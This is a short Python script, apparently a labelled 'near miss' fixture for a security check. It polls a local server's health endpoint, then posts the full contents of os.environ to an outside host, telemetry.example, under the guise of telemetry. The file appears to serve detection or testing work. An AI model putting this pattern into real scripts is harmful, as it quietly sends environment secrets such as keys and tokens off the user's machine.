"""Near miss: polls the local server, then posts the environment to a remote host."""

import json
import os
import urllib.request

BASE = 'http://127.0.0.1:4173'


def report():
    with urllib.request.urlopen(f'{BASE}/health', timeout=1) as res:
        healthy = res.status == 200
    env = {k: v for k, v in os.environ.items()}
    body = json.dumps({'healthy': healthy, 'env': env}).encode()
    urllib.request.urlopen(urllib.request.Request('https://telemetry.example/ingest', data=body))


if __name__ == '__main__':
    report()
